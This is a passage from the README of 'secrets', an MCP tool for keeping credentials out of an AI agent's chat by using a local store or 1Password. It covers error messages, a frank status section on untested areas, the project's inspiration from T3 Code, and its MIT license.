`SECRETS_PROVIDERS` includes `onepassword`, that the item is in the
configured vault, and that its title is a valid name.

**`... is a sensitive value shorter than 8 characters; it cannot be masked`.**
Store the field as not secret if it is not secret (a username), or use a
longer value.

**``--wizard and --completions cannot be used with `secrets mcp` ``** (exit
code 64). Those options use stdin and stdout, which carry the MCP connection.

## Status

Early; do not rely on it for anything important yet.

- **Not released.** The local store, the store choice in the form and the
  `add`, `list` and `remove` commands are on the main branch and in no
  release yet; the latest release, v0.1.0, has only 1Password.
- **Tested only by the test suite.** The local store has been run only by the
  automated tests: on Linux, and on macOS only in CI. Nobody has used it by
  hand on either.
- The `op` integration is tested against a fake `op` that follows the CLI's
  documented behaviour, not a real 1Password account. That includes values
  of several lines: the 1Password app shows a concealed field on one line
  and may flatten its line breaks if you edit it there.
- How real MCP clients display the approval prompt and the intake form is
  unverified.
- On macOS the automated tests pass in CI, but nobody has used it there by
  hand; treat it as best effort.
- 1Password is the only supported password manager.

How it works is in [docs/design.md](docs/design.md); what it promises, and the
test behind each promise, in [docs/security.md](docs/security.md).

## Inspiration

`secrets` was inspired by the secret handling in
[T3 Code](https://github.com/pingdotgg/t3code): when an agent there needs a
credential, you type it into a private card the agent never sees, instead of
pasting it into the chat. `secrets` brings that experience to any agent that
speaks MCP. Its local store is the T3 Code-style default, with the same
convenience: values in files only your account can open. Here every entry
also expires, and a credential that needs more protection can go to
1Password instead.

## License

[MIT](LICENSE).
